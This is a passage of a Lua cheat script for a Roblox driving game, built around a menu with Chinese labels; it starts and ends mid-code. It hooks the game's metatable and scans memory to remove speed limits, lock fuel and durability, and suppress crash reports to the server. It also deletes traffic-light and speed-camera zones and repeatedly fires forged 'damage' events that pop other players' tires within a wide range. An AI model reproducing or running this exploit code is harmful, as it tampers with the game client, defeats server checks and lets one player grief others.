                    ClearCollisions(vehicle)
                end

                clearCollisionsChildAdded = vehiclesFolder.ChildAdded:Connect(function(newVehicle)
                    task.wait(0.5)
                    if clearCollisionsEnabled then
                        ClearCollisions(newVehicle)
                    end
                end)
            else
                if clearCollisionsChildAdded then
                    clearCollisionsChildAdded:Disconnect()
                    clearCollisionsChildAdded = nil
                end
            end
        end
    })
end)

run = function(func) func() end
run(function()
    local speedLimitEnabled = false
    local oldSpeed          = {}

    local function SetupHook()
        local mt          = getrawmetatable(game)
        local oldNamecall = mt.__namecall
        setreadonly(mt, false)
        mt.__namecall = newcclosure(function(self, ...)
            local method = getnamecallmethod()
            local args   = {...}
            if method == "FindFirstChild" and self and self.Name == "Config" then
                local result = oldNamecall(self, ...)
                if speedLimitEnabled and result then
                    if result.Name == "MaxSpeed" or result.Name == "CurMaxSpeed" then
                        if not oldSpeed[result] then
                            oldSpeed[result] = result.Value
                        end
                        result.Value = 9999999
                    end
                end
                return result
            end

            return oldNamecall(self, ...)
        end)

        setreadonly(mt, true)
    end

    SetupHook()
    GuardTab:Toggle({
        Title = "关闭速度限制",
        Default = false,
        Callback = function(state)
            speedLimitEnabled = state
            if not state then
                for obj, val in pairs(oldSpeed) do
                    pcall(function() obj.Value = val end)
                end
                oldSpeed = {}
            end
        end
    })
end)

run = function(func) func() end
run(function()
    local speedLimitEnabled = false
    local oldGetSpeedLimit  = nil

    local function SetupHook()
        local Algorithms = require(game.ReplicatedStorage.Modules.Algorithms)
        oldGetSpeedLimit = Algorithms.getSpeedLimitAtPos
        Algorithms.getSpeedLimitAtPos = function(...)
            if speedLimitEnabled then
                return 9999
            end
            return oldGetSpeedLimit(...)
        end
    end

    SetupHook()
    GuardTab:Toggle({
        Title = "拦截路段限速",
        Default = false,
        Callback = function(state)
            speedLimitEnabled = state
        end
    })
end)

run = function(func) func() end
run(function()
    local vehicleDurabilityEnabled        = false
    local vehicleDurabilityConnections    = {}
    local vehicleDurabilityChildAdded     = nil
    local vehicleDurabilityOriginalValues = {}

    local function SetupMetatableHook()
        local mt          = getrawmetatable(game)
        local oldNamecall = mt.__namecall
        setreadonly(mt, false)
        mt.__namecall = newcclosure(function(self, ...)
            local method = getnamecallmethod()
            local args   = {...}
            if method == "FireServer" and tostring(self) == "PlayerEvent" then
                if args[1] == "vehicle" then
                    if args[2] == "collision" then
                        if vehicleDurabilityEnabled then
                            return
                        end
                    end
                end
            end

            return oldNamecall(self, ...)
        end)

        setreadonly(mt, true)
    end

    SetupMetatableHook()

    local function GetVehiclesFolder()
        return workspace.Gameplay:FindFirstChild("Vehicles")
    end

    local function LockDurability(vehicle)
        local config = vehicle:FindFirstChild("Config")
        if config then
            local durability = config:FindFirstChild("Durability")
            if durability and durability:IsA("ValueBase") then
                if not vehicleDurabilityOriginalValues[vehicle] then
                    vehicleDurabilityOriginalValues[vehicle] = durability.Value
                end
                durability.Value = 100
                local conn = durability.Changed:Connect(function()
                    if vehicleDurabilityEnabled and durability.Value < 100 then
                        durability.Value = 100
                    end
                end)
                table.insert(vehicleDurabilityConnections, conn)
            end

            local cleanliness = config:FindFirstChild("Cleanliness")
            if cleanliness and cleanliness:IsA("ValueBase") then
                if not vehicleDurabilityOriginalValues["Cleanliness_" .. tostring(vehicle)] then
                    vehicleDurabilityOriginalValues["Cleanliness_" .. tostring(vehicle)] = cleanliness.Value
                end
                cleanliness.Value = 100
                local conn = cleanliness.Changed:Connect(function()
                    if vehicleDurabilityEnabled and cleanliness.Value < 100 then
                        cleanliness.Value = 100
                    end
                end)
                table.insert(vehicleDurabilityConnections, conn)
            end

            local cleanlinessDirt = config:FindFirstChild("CleanlinessDirt")
            if cleanlinessDirt and cleanlinessDirt:IsA("ValueBase") then
                if not vehicleDurabilityOriginalValues["CleanlinessDirt_" .. tostring(vehicle)] then
                    vehicleDurabilityOriginalValues["CleanlinessDirt_" .. tostring(vehicle)] = cleanlinessDirt.Value
                end
                cleanlinessDirt.Value = 100
                local conn = cleanlinessDirt.Changed:Connect(function()
                    if vehicleDurabilityEnabled and cleanlinessDirt.Value < 100 then
                        cleanlinessDirt.Value = 100
                    end
                end)
                table.insert(vehicleDurabilityConnections, conn)
            end

            local cleanlinessSnow = config:FindFirstChild("CleanlinessSnow")
            if cleanlinessSnow and cleanlinessSnow:IsA("ValueBase") then
                if not vehicleDurabilityOriginalValues["CleanlinessSnow_" .. tostring(vehicle)] then
                    vehicleDurabilityOriginalValues["CleanlinessSnow_" .. tostring(vehicle)] = cleanlinessSnow.Value
                end
                cleanlinessSnow.Value = 100
                local conn = cleanlinessSnow.Changed:Connect(function()
                    if vehicleDurabilityEnabled and cleanlinessSnow.Value < 100 then
                        cleanlinessSnow.Value = 100
                    end
                end)
                table.insert(vehicleDurabilityConnections, conn)
            end
        end
    end

    local function RestoreDurability(vehicle)
        pcall(function()
            local config = vehicle:FindFirstChild("Config")
            if config then
                local durability = config:FindFirstChild("Durability")
                if durability and durability:IsA("ValueBase") then
                    durability.Value = vehicleDurabilityOriginalValues[vehicle] or 100
                end

                local cleanliness = config:FindFirstChild("Cleanliness")
                if cleanliness and cleanliness:IsA("ValueBase") then
                    cleanliness.Value = vehicleDurabilityOriginalValues["Cleanliness_" .. tostring(vehicle)] or 100
                end

                local cleanlinessDirt = config:FindFirstChild("CleanlinessDirt")
                if cleanlinessDirt and cleanlinessDirt:IsA("ValueBase") then
                    cleanlinessDirt.Value = vehicleDurabilityOriginalValues["CleanlinessDirt_" .. tostring(vehicle)] or 100
                end

                local cleanlinessSnow = config:FindFirstChild("CleanlinessSnow")
                if cleanlinessSnow and cleanlinessSnow:IsA("ValueBase") then
                    cleanlinessSnow.Value = vehicleDurabilityOriginalValues["CleanlinessSnow_" .. tostring(vehicle)] or 100
                end
            end
        end)
    end

    GuardTab:Toggle({
        Title = "无限耐久",
        Default = false,
        Callback = function(state)
            vehicleDurabilityEnabled = state
            local VehiclesFolder = GetVehiclesFolder()
            if not VehiclesFolder then return end
            if state then
                for _, vehicle in ipairs(VehiclesFolder:GetChildren()) do
                    LockDurability(vehicle)
                end

                vehicleDurabilityChildAdded = VehiclesFolder.ChildAdded:Connect(function(newVehicle)
                    task.wait(0.3)
                    if vehicleDurabilityEnabled then
                        LockDurability(newVehicle)
                    end
                end)
            else
                if vehicleDurabilityChildAdded then
                    vehicleDurabilityChildAdded:Disconnect()
                    vehicleDurabilityChildAdded = nil
                end

                for _, conn in ipairs(vehicleDurabilityConnections) do
                    pcall(function() conn:Disconnect() end)
                end
                vehicleDurabilityConnections = {}
                for vehicle, _ in pairs(vehicleDurabilityOriginalValues) do
                    RestoreDurability(vehicle)
                end
                vehicleDurabilityOriginalValues = {}
            end
        end
    })
end)

run = function(func) func() end
run(function()
    local fuelLockEnabled     = false
    local fuelLockConnections = {}
    local fuelLockChildAdded  = nil
    local fuelOriginalValues  = {}
    GuardTab:Toggle({
        Title = "无限燃油",
        Value = fuelLockEnabled,
        Callback = function(state)
            fuelLockEnabled = state
            local VehiclesFolder = ws.Gameplay:FindFirstChild("Vehicles")
            if not VehiclesFolder then return end
            if state then

                local function lockFuel(vehicle)
                    local config = vehicle:FindFirstChild("Config")
                    if config then
                        local fuel = config:FindFirstChild("Fuel")
                        if fuel and fuel:IsA("ValueBase") then
                            if not fuelOriginalValues[vehicle] then
                                fuelOriginalValues[vehicle] = fuel.Value
                            end
                            fuel.Value = 14
                            local conn = fuel.Changed:Connect(function()
                                if fuelLockEnabled and fuel.Value < 14 then
                                    fuel.Value = 14
                                end
                            end)
                            table.insert(fuelLockConnections, conn)
                        end
                    end
                end

                for _, vehicle in ipairs(VehiclesFolder:GetChildren()) do
                    lockFuel(vehicle)
                end

                fuelLockChildAdded = VehiclesFolder.ChildAdded:Connect(function(newVehicle)
                    task.wait(0.3)
                    if fuelLockEnabled then
                        lockFuel(newVehicle)
                    end
                end)
            else
                if fuelLockChildAdded then
                    fuelLockChildAdded:Disconnect()
                    fuelLockChildAdded = nil
                end
                for _, conn in ipairs(fuelLockConnections) do
                    pcall(function()
                        conn:Disconnect()
                    end)
                end
                fuelLockConnections = {}
                for vehicle, originalValue in pairs(fuelOriginalValues) do
                    pcall(function()
                        local config = vehicle:FindFirstChild("Config")
                        if config then
                            local fuel = config:FindFirstChild("Fuel")
                            if fuel and fuel:IsA("ValueBase") then
                                fuel.Value = originalValue
                            end
                        end
                    end)
                end
                fuelOriginalValues = {}
            end
        end
    })
end)
    GuardTab:Divider({ Title = "车辆功能" })
run = function(func) func() end
run(function()
    local antiCollisionStallEnabled = false
    local gameRulesTable = nil
    local originalStallSpeed = nil

    local function findGameRules()
        if gameRulesTable then return end
        for _, v in pairs(getgc(true)) do
            if type(v) == "table"
                and rawget(v, "vehicleCrashStallsSpeedMph")
                and rawget(v, "velocityToMph")
                and rawget(v, "vehicleCrashSpeedMph") then
                gameRulesTable = v
                originalStallSpeed = rawget(v, "vehicleCrashStallsSpeedMph")
                if antiCollisionStallEnabled then
                    rawset(v, "vehicleCrashStallsSpeedMph", 999999)
                end
                break
            end
        end
    end

    findGameRules()

    GuardTab:Toggle({
        Title = "防碰撞熄火",
        Default = false,
        Callback = function(state)
            antiCollisionStallEnabled = state
            if not gameRulesTable then
                findGameRules()
            end
            if not gameRulesTable then return end
            if state then
                rawset(gameRulesTable, "vehicleCrashStallsSpeedMph", 999999)
            else
                rawset(gameRulesTable, "vehicleCrashStallsSpeedMph", originalStallSpeed or 45)
            end
        end
    })

    task.spawn(function()
        while true do
            task.wait(1)
            if antiCollisionStallEnabled then
                if not gameRulesTable then
                    findGameRules()
                else
                    if rawget(gameRulesTable, "vehicleCrashStallsSpeedMph") ~= 999999 then
                        rawset(gameRulesTable, "vehicleCrashStallsSpeedMph", 999999)
                    end
                end
            end
        end
    end)
end)

local run = function(func) func() end

run(function()
    local accelValue = 30
    local accelEnabled = false

    GuardTab:Slider({
        Title = "自定义车辆加速",
        Value = { Min = 5, Max = 100, Default = 30 },
        Callback = function(value)
            accelValue = value
        end
    })

    GuardTab:Toggle({
        Title = "启用车辆加速",
        Default = false,
        Callback = function(state)
            accelEnabled = state
        end
    })

    local function applyAcceleration()
        local vehicles = workspace:FindFirstChild("Gameplay")
        if not vehicles then return end

        vehicles = vehicles:FindFirstChild("Vehicles")
        if not vehicles then return end

        for _, vehicle in pairs(vehicles:GetChildren()) do
            if vehicle:IsA("Model") then
                local config = vehicle:FindFirstChild("Config")
                if config then
                    local success, data = pcall(require, config)
                    if success and type(data) == "table" then
                        if rawget(data, "ACCELERATION") then
                            rawset(data, "ACCELERATION", accelEnabled and accelValue or 1)
                        end
                    end
                end
            end
        end
    end

    task.spawn(function()
        while true do
            task.wait(1)
            if accelEnabled then
                applyAcceleration()
            end
        end
    end)
end)
run = function(func) func() end
run(function()
    local RunService = game:GetService("RunService")
    local VELOCITY_TO_MPH = 0.7

    local targetMph = 163
    local speedEnabled = false
    local vehicleModule = nil
    local configSpeed = targetMph
    local maxSpeedValue = targetMph / VELOCITY_TO_MPH

    local function findVehicleModule()
        if vehicleModule then return end
        for _, v in pairs(getgc(true)) do
            if type(v) == "table"
                and rawget(v, "startVehicle")
                and rawget(v, "maxSpeed")
                and rawget(v, "absSpeed")
                and rawget(v, "gearChange") then
                vehicleModule = v
                break
            end
        end
    end

    findVehicleModule()

    GuardTab:Slider({
        Title = "自定义速度上限",
        Value = { Min = 80, Max = 1000, Default = 163 },
        Callback = function(value)
            targetMph = value
            maxSpeedValue = targetMph / VELOCITY_TO_MPH
            configSpeed = targetMph
        end
    })

    GuardTab:Toggle({
        Title = "启用速度上限",
        Default = false,
        Callback = function(state)
            speedEnabled = state
            if state then
                findVehicleModule()
                if vehicleModule then
                    rawset(vehicleModule, "maxSpeed", maxSpeedValue)
                    local gc = rawget(vehicleModule, "gearChange")
                    if type(gc) == "table" and #gc > 1 then
                        local n = #gc
                        for i = 2, n do
                            gc[i] = ((i - 1) / (n - 1)) * maxSpeedValue
                        end
                    end
                end
            end
        end
    })

    RunService.Heartbeat:Connect(function()
        if not speedEnabled then return end
        if not vehicleModule then
            findVehicleModule()
            return
        end
        if rawget(vehicleModule, "maxSpeed") ~= maxSpeedValue then
            rawset(vehicleModule, "maxSpeed", maxSpeedValue)
            local gc = rawget(vehicleModule, "gearChange")
            if type(gc) == "table" and #gc > 1 then
                local n = #gc
                for i = 2, n do
                    gc[i] = ((i - 1) / (n - 1)) * maxSpeedValue
                end
            end
        end
    end)

    task.spawn(function()
        while true do
            task.wait(1)
            if speedEnabled then
                for _, v in pairs(getgc(true)) do
                    if type(v) == "table"
                        and rawget(v, "MAX_SPEED")
                        and rawget(v, "ACCELERATION")
                        and rawget(v, "MAX_FUEL") then
                        rawset(v, "MAX_SPEED", configSpeed)
                    end
                end
            end
        end
    end)
end)
    GuardTab:Divider({ Title = "防止犯罪" })
run = function(func) func() end
run(function()
    local trafficLightEnabled    = false
    local trafficLightConnection = nil
    GuardTab:Toggle({
        Title = "防红绿灯",
        Value = trafficLightEnabled,
        Callback = function(state)
            trafficLightEnabled = state
            local world               = ws:FindFirstChild("World")
            local interactive         = world and world:FindFirstChild("Interactive")
            local intersectionsFolder = interactive and interactive:FindFirstChild("Intersections")
            if not intersectionsFolder then return end
            if state then
                for _, obj in ipairs(intersectionsFolder:GetDescendants()) do
                    if obj.Name == "_TrafficLightArea" then
                        obj:Destroy()
                    end
                end
                trafficLightConnection = intersectionsFolder.DescendantAdded:Connect(function(descendant)
                    if descendant.Name == "_TrafficLightArea" then
                        task.defer(function()
                            if descendant and descendant.Parent then
                                descendant:Destroy()
                            end
                        end)
                    end
                end)
            else
                if trafficLightConnection then
                    trafficLightConnection:Disconnect()
                    trafficLightConnection = nil
                end
            end
        end
    })
end)

run(function()
    local speedCameraEnabled    = false
    local speedCameraConnection = nil
    GuardTab:Toggle({
        Title = "防测速仪",
        Value = speedCameraEnabled,
        Callback = function(state)
            speedCameraEnabled = state
            local world       = ws:FindFirstChild("World")
            local interactive = world and world:FindFirstChild("Interactive")
            if not interactive then return end
            if state then
                for _, obj in ipairs(interactive:GetDescendants()) do
                    if obj.Name == "_SpeedCameraArea" then
                        obj:Destroy()
                    end
                end
                speedCameraConnection = interactive.DescendantAdded:Connect(function(descendant)
                    if descendant.Name == "_SpeedCameraArea" then
                        task.defer(function()
                            if descendant and descendant.Parent then
                                descendant:Destroy()
                            end
                        end)
                    end
                end)
            else
                if speedCameraConnection then
                    speedCameraConnection:Disconnect()
                    speedCameraConnection = nil
                end
            end
        end
    })
end)
GuardTab:Divider({ Title = "" })
GuardTab:Divider({ Title = "" })
GuardTab:Divider({ Title = "" })
GuardTab:Divider({ Title = "" })
GuardTab:Divider({ Title = "" })
GuardTab:Divider({ Title = "" }) 
    local about = DS:Tab({
    Title = "视觉",
    Icon = "palette"
})
run = function(func) func() end
run(function()
    _G.Camera = {
        ZoomEnabled = false,
        FOVEnabled = false,
        ZoomDistance = 128,
        FieldOfView = 70,
        Connection = nil
    }

    local Players     = game:GetService("Players")
    local RunService  = game:GetService("RunService")
    local Workspace   = game:GetService("Workspace")
    local LocalPlayer = Players.LocalPlayer

    local function applyCameraSettings()
        if not LocalPlayer then return end
        if _G.Camera.ZoomEnabled then
            LocalPlayer.CameraMaxZoomDistance = _G.Camera.ZoomDistance
        end

        if _G.Camera.FOVEnabled and Workspace.CurrentCamera then
            Workspace.CurrentCamera.FieldOfView = _G.Camera.FieldOfView
        end
    end

    local function resetCameraSettings()
        if LocalPlayer then
            LocalPlayer.CameraMaxZoomDistance = 128
        end

        if Workspace.CurrentCamera then
            Workspace.CurrentCamera.FieldOfView = 70
        end
    end

    local function startLoop()
        if _G.Camera.Connection then
            _G.Camera.Connection:Disconnect()
        end
        _G.Camera.Connection = RunService.Heartbeat:Connect(function()
            applyCameraSettings()
        end)
    end

    local function stopLoop()
        if _G.Camera.Connection then
            _G.Camera.Connection:Disconnect()
            _G.Camera.Connection = nil
        end
        resetCameraSettings()
    end

    Workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(function()
        if _G.Camera.FOVEnabled and Workspace.CurrentCamera then
            Workspace.CurrentCamera.FieldOfView = _G.Camera.FieldOfView
        end
    end)

    _G.CameraFunctions = {
        apply = applyCameraSettings,
        reset = resetCameraSettings,
        start = startLoop,
        stop = stopLoop
    }
end)

run(function()
    about:Toggle({
        Title = "开启/关闭缩放距离",
        Default = false,
        Callback = function(Value)
            _G.Camera.ZoomEnabled = Value
            if _G.Camera.ZoomEnabled or _G.Camera.FOVEnabled then
                _G.CameraFunctions.start()
            else
                _G.CameraFunctions.stop()
            end
        end
    })
    about:Slider({
        Title = "设置缩放距离",
        Value = { Min = 128, Max = 200000, Default = 128 },
        Callback = function(Value)
            _G.Camera.ZoomDistance = Value
            if _G.Camera.ZoomEnabled then
                game:GetService("Players").LocalPlayer.CameraMaxZoomDistance = Value
            end
        end
    })
about:Divider()
    about:Toggle({
        Title = "开启/关闭焦距",
        Default = false,
        Callback = function(Value)
            _G.Camera.FOVEnabled = Value
            if _G.Camera.ZoomEnabled or _G.Camera.FOVEnabled then
                _G.CameraFunctions.start()
            else
                _G.CameraFunctions.stop()
            end
        end
    })
    about:Slider({
        Title = "设置焦距",
        Value = { Min = 0.1, Max = 120, Default = 70 },
        Callback = function(Value)
            _G.Camera.FieldOfView = Value
            if _G.Camera.FOVEnabled and game.Workspace.CurrentCamera then
                game.Workspace.CurrentCamera.FieldOfView = Value
            end
        end
    })
end)

about:Divider()
local run = function(func) func() end

run(function()
    local Lighting = game:GetService("Lighting")
    local RunService = game:GetService("RunService")

    local NightVision = {
        Active = false,
        Brightness = 1,
        UpdateInterval = 0.2,
        OriginalSettings = {
            Ambient = Lighting.Ambient,
            OutdoorAmbient = Lighting.OutdoorAmbient,
            Brightness = Lighting.Brightness,
            ClockTime = Lighting.ClockTime
        },
        Connection = nil
    }

    about:Slider({
        Title = "设置夜视亮度",
        Value = { Min = 1, Max = 30, Default = 1 },
        Callback = function(Value)
            NightVision.Brightness = Value
            if NightVision.Active then
                Lighting.Brightness = Value
            end
        end
    })

    about:Toggle({
        Title = "开启/关闭夜视",
        Default = false,
        Callback = function(Enabled)
            if NightVision.Connection then
                NightVision.Connection:Disconnect()
                NightVision.Connection = nil
            end
            NightVision.Active = Enabled
            if Enabled then
                Lighting.Ambient = Color3.new(1, 1, 1)
                Lighting.OutdoorAmbient = Color3.new(1, 1, 1)
                Lighting.Brightness = NightVision.Brightness
                Lighting.ClockTime = 12
                NightVision.Connection = RunService.Heartbeat:Connect(function()
                    Lighting.Ambient = Color3.new(1, 1, 1)
                    Lighting.OutdoorAmbient = Color3.new(1, 1, 1)
                    Lighting.Brightness = NightVision.Brightness
                end)
            else
                for setting, value in pairs(NightVision.OriginalSettings) do
                    Lighting[setting] = value
                end
            end
        end
    })
end)
local run = function(func) func() end

run(function()
    local Lighting = game:GetService("Lighting")
    local RunService = game:GetService("RunService")

    local FogController = {
        _originalFogEnd = Lighting.FogEnd,
        _originalAtmospheres = {},
        _active = false,
        _connection = nil
    }

    for _, obj in pairs(Lighting:GetDescendants()) do
        if obj:IsA("Atmosphere") then
            table.insert(FogController._originalAtmospheres, obj:Clone())
        end
    end

    local function UpdateFog(state)
        if state then
            Lighting.FogEnd = 100000
            for _, obj in pairs(Lighting:GetDescendants()) do
                if obj:IsA("Atmosphere") then
                    obj:Destroy()
                end
            end
        else
            Lighting.FogEnd = FogController._originalFogEnd
            for _, atmosphere in pairs(FogController._originalAtmospheres) do
                atmosphere:Clone().Parent = Lighting
            end
        end
    end

    local function SetActive(state)
        FogController._active = state
        if FogController._connection then
            FogController._connection:Disconnect()
            FogController._connection = nil
        end
        UpdateFog(state)
        if state then
            FogController._connection = RunService.Heartbeat:Connect(function()
                if Lighting.FogEnd ~= 100000 then
                    Lighting.FogEnd = 100000
                end
                for _, obj in pairs(Lighting:GetDescendants()) do
                    if obj:IsA("Atmosphere") then
                        obj:Destroy()
                    end
                end
            end)
        end
    end

    about:Toggle({
        Title = "除雾",
        Default = false,
        Callback = function(Value)
            SetActive(Value)
        end
    })
end)
about:Toggle({
    Title = "无阴影",
    Default = false,
    Callback = function(Value)
        Lighting.GlobalShadows = not Value
    end
})
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })   
 
  local pt = DS:Tab({ Title = "破胎", Icon = "cnmd" })

    pt:Divider({ Title = "" })

run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer
    local ReplicatedStorage = game:GetService("ReplicatedStorage")

    local Event = ReplicatedStorage:WaitForChild("Remote"):WaitForChild("PlayerEvent")

    local autoPopEnabled = false
    local tireRange = 200
    local popInterval = 0.05
    local popCoroutine = nil

    local function collectWheelCollisions(instance, out)
        for _, child in ipairs(instance:GetChildren()) do
            if child:IsA("BasePart") and child.Name == "WheelCollision" then
                table.insert(out, child)
            else
                collectWheelCollisions(child, out)
            end
        end
    end

    local function getTires()
        local tires = {}
        local gameplay = workspace:FindFirstChild("Gameplay")
        if not gameplay then return tires end
        local vehicles = gameplay:FindFirstChild("Vehicles")
        if not vehicles then return tires end

        for _, vehicle in ipairs(vehicles:GetChildren()) do
            if vehicle:IsA("Model") then
                collectWheelCollisions(vehicle, tires)
            end
        end
        return tires
    end

    local function getOrigin()
        local cam = workspace.CurrentCamera
        if cam then return cam.CFrame.Position end
        local char = LocalPlayer.Character
        local hrp = char and char:FindFirstChild("HumanoidRootPart")
        return hrp and hrp.Position or Vector3.new(0, 0, 0)
    end

    local function popTire(tirePart)
        if not tirePart or not tirePart.Parent then return end
        local origin = getOrigin()
        local direction = (tirePart.Position - origin).Unit
        pcall(function()
            Event:FireServer("damage", {
                targetTire = tirePart,
                shotCode = {
                    origin,
                    direction
                },
                pos = tirePart.Position
            })
        end)
    end

    local function startPopLoop()
        if popCoroutine then
            task.cancel(popCoroutine)
            popCoroutine = nil
        end

        popCoroutine = task.spawn(function()
            while autoPopEnabled do
                local char = LocalPlayer.Character
                local hrp = char and char:FindFirstChild("HumanoidRootPart")
                if hrp then
                    local myPos = hrp.Position
                    for _, tirePart in ipairs(getTires()) do
                        if tirePart and tirePart.Parent then
                            local dist = (myPos - tirePart.Position).Magnitude
                            if dist <= tireRange then
                                popTire(tirePart)
                            end
                        end
                    end
                end
                task.wait(popInterval)
            end
        end)
    end

    pt:Toggle({
        Title = "自动打爆车胎",
        Default = false,
        Callback = function(Value)
            autoPopEnabled = Value
            if Value then
                startPopLoop()
            else
                if popCoroutine then
                    task.cancel(popCoroutine)
                    popCoroutine = nil
                end
            end
        end
    })

    pt:Slider({
        Title = "打胎范围",
        Value = { Min = 10, Max = 9999, Default = 200 },
        Callback = function(Value)
            tireRange = Value
        end
    })
end)
  
  local yl = DS:Tab({ Title = "娱乐", Icon = "cnmd" })

local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local LocalPlayer = Players.LocalPlayer

    local currentAnimId = nil
    local animEnabled = false
    local originalAnimateScript = nil

    local DefaultAnimations = {
        idle1 = "180435571",
        idle2 = "180435571",
        walk = "180426354",
        run = "180435874",
        jump = "180426354",
        climb = "180426354",
        fall = "180426354"
    }

    local AnimationPacks = {
        vampire = { name = "吸血鬼", idle1 = "1083445855", idle2 = "1083450166", walk = "1083473930", run = "1083462077", jump = "1083455352", climb = "1083439238", fall = "1083443587" },
        hero = { name = "英雄", idle1 = "616111295", idle2 = "616113536", walk = "616122287", run = "616117076", jump = "616115533", climb = "616104706", fall = "616108001" },
        zombie = { name = "经典僵尸", idle1 = "616158929", idle2 = "616160636", walk = "616168032", run = "616163682", jump = "616161997", climb = "616156119", fall = "616157476" },
        mage = { name = "法师", idle1 = "707742142", idle2 = "707855907", walk = "707897309", run = "707861613", jump = "707853694", climb = "707826056", fall = "707829716" },
        ghost = { name = "幽灵", idle1 = "616006778", idle2 = "616008087", walk = "616010382", run = "616013216", jump = "616008936", climb = "616003713", fall = "616005863" },
        elder = { name = "长者", idle1 = "845397899", idle2 = "845400520", walk = "845403856", run = "845386501", jump = "845398858", climb = "845392038", fall = "845396048" },
        float = { name = "悬浮", idle1 = "616006778", idle2 = "616008087", walk = "616013216", run = "616010382", jump = "616008936", climb = "616003713", fall = "616005863" },
        astronaut = { name = "宇航员", idle1 = "891621366", idle2 = "891633237", walk = "891667138", run = "891636393", jump = "891627522", climb = "891609353", fall = "891617961" },
        ninja = { name = "忍者", idle1 = "656117400", idle2 = "656118341", walk = "656121766", run = "656118852", jump = "656117878", climb = "656114359", fall = "656115606" },
        werewolf = { name = "狼人", idle1 = "1083195517", idle2 = "1083214717", walk = "1083178339", run = "1083216690", jump = "1083218792", climb = "1083182000", fall = "1083189019" },
        cartoon = { name = "卡通", idle1 = "742637544", idle2 = "742638445", walk = "742640026", run = "742638842", jump = "742637942", climb = "742636889", fall = "742637151" },
        pirate = { name = "海盗", idle1 = "750781874", idle2 = "750782770", walk = "750785693", run = "750783738", jump = "750782230", climb = "750779899", fall = "750780242" },
        stealth = { name = "潜行", idle1 = "1132473842", idle2 = "1132477671", walk = "1132510133", run = "1132494274", jump = "1132489853", climb = "1132461372", fall = "1132469004" },
        toy = { name = "玩具", idle1 = "782841498", idle2 = "782845736", walk = "782843345", run = "782842708", jump = "782847020", climb = "782843869", fall = "782846423" },
        knight = { name = "骑士", idle1 = "657595757", idle2 = "657568135", walk = "657552124", run = "657564596", jump = "658409194", climb = "658360781", fall = "657600338" },
        confident = { name = "自信", idle1 = "1069977950", idle2 = "1069987858", walk = "1070017263", run = "1070001516", jump = "1069984524", climb = "1069946257", fall = "1069973677" },
        popstar = { name = "流行明星", idle1 = "1212900985", idle2 = "1212900985", walk = "1212980338", run = "1212980348", jump = "1212954642", climb = "1213044953", fall = "1212900995" },
        princess = { name = "公主", idle1 = "941003647", idle2 = "941013098", walk = "941028902", run = "941015281", jump = "941008832", climb = "940996062", fall = "941000007" },
        cowboy = { name = "牛仔", idle1 = "1014390418", idle2 = "1014398616", walk = "1014421541", run = "1014401683", jump = "1014394726", climb = "1014380606", fall = "1014384571" },
        patrol = { name = "巡逻", idle1 = "1149612882", idle2 = "1150842221", walk = "1151231493", run = "1150967949", jump = "1150944216", climb = "1148811837", fall = "1148863382" }
    }

    local function saveOriginalAnimation()
        local char = LocalPlayer.Character
        if not char then return end
        local oldAnim = char:FindFirstChild("Animate")
        if oldAnim and not originalAnimateScript then
            originalAnimateScript = oldAnim:Clone()
        end
    end

    local function setAnimation(animData)
        local player = game.Players.LocalPlayer
        if not player or not player.Character then return false end

        local animate = player.Character:FindFirstChild("Animate")
        if not animate then return false end

        saveOriginalAnimation()

        animate.Disabled = true
        task.wait(0.1)

        if animate.idle and animate.idle.Animation1 then
            animate.idle.Animation1.AnimationId = "rbxassetid://" .. animData.idle1
        end
        if animate.idle and animate.idle.Animation2 then
            animate.idle.Animation2.AnimationId = "rbxassetid://" .. animData.idle2
        end
        if animate.walk and animate.walk.WalkAnim then
            animate.walk.WalkAnim.AnimationId = "rbxassetid://" .. animData.walk
        end
        if animate.run and animate.run.RunAnim then
            animate.run.RunAnim.AnimationId = "rbxassetid://" .. animData.run
        end
        if animate.jump and animate.jump.JumpAnim then
            animate.jump.JumpAnim.AnimationId = "rbxassetid://" .. animData.jump
        end
        if animate.climb and animate.climb.ClimbAnim then
            animate.climb.ClimbAnim.AnimationId = "rbxassetid://" .. animData.climb
        end
        if animate.fall and animate.fall.FallAnim then
            animate.fall.FallAnim.AnimationId = "rbxassetid://" .. animData.fall
        end

        animate.Disabled = false
        return true
    end

    local function resetToDefault()
        local player = game.Players.LocalPlayer
        if not player or not player.Character then return end

        if originalAnimateScript then
            local currentAnimate = player.Character:FindFirstChild("Animate")
            if currentAnimate then
                currentAnimate:Destroy()
            end
            local restoredAnimate = originalAnimateScript:Clone()
            restoredAnimate.Parent = player.Character
        else
            local animate = player.Character:FindFirstChild("Animate")
            if not animate then return end

            animate.Disabled = true
            task.wait(0.1)

            local function setId(obj, id)
                if obj and id then obj.AnimationId = "http://www.roblox.com/asset/?id=" .. tostring(id) end
            end

            if animate.idle then
                setId(animate.idle:FindFirstChild("Animation1"), DefaultAnimations.idle1)
                setId(animate.idle:FindFirstChild("Animation2"), DefaultAnimations.idle2)
            end
            if animate.walk then setId(animate.walk:FindFirstChild("WalkAnim"), DefaultAnimations.walk) end
            if animate.run then setId(animate.run:FindFirstChild("RunAnim"), DefaultAnimations.run) end
            if animate.jump then setId(animate.jump:FindFirstChild("JumpAnim"), DefaultAnimations.jump) end
            if animate.climb then setId(animate.climb:FindFirstChild("ClimbAnim"), DefaultAnimations.climb) end
            if animate.fall then setId(animate.fall:FindFirstChild("FallAnim"), DefaultAnimations.fall) end

            animate.Disabled = false
        end
    end

    local function reapplyAnimation()
        if animEnabled and currentAnimId then
            task.wait(0.5)
            setAnimation(currentAnimId)
        end
    end

    if LocalPlayer.Character then
        saveOriginalAnimation()
    end

    LocalPlayer.CharacterAdded:Connect(function()
        originalAnimateScript = nil
        task.wait(0.5)
        saveOriginalAnimation()
        reapplyAnimation()
    end)

    local packNames = {}
    for _, pack in pairs(AnimationPacks) do
        table.insert(packNames, pack.name)
    end

    yl:Dropdown({
        Title = "选择动画包",
        Values = packNames,
        Default = "法师",
        Callback = function(selected)
            for _, pack in pairs(AnimationPacks) do
                if pack.name == selected then
                    currentAnimId = pack
                    if animEnabled then
                        setAnimation(pack)
                    end
                    break
                end
            end
        end
    })

    yl:Toggle({
        Title = "开启/关闭动画包",
        Default = false,
        Callback = function(Value)
            animEnabled = Value
            if Value then
                if currentAnimId then
                    setAnimation(currentAnimId)
                else
